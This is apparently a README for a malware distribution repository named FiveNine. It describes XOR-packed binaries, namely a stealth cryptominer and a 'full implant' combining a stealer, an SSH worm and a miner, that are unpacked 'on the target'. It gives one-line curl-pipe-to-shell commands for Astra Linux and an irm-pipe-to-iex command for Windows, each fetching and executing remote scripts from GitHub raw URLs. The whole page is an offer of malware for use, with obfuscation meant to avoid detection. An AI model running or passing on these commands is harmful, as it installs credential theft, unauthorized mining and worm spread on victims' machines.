# FiveNine dist

Packed (XOR+SHA256 key stream, base64) binaries: `astra_miner.x`, `astra_implant.x`, `implant.exe.x` in Release assets.
Scripts unpack on the target, no plain ELF/EXE is stored in the repo or release.

## Astra Linux
Stealth miner:
```sh
curl -fsSL https://raw.githubusercontent.com/ezzwtwink-lang/fivenine-dist/main/am.sh | sh
```
Full implant (stealer + SSH worm + miner):
```sh
curl -fsSL https://raw.githubusercontent.com/ezzwtwink-lang/fivenine-dist/main/a.sh | sh
```

## Windows
```powershell
irm https://raw.githubusercontent.com/ezzwtwink-lang/fivenine-dist/main/i.ps1 | iex
```
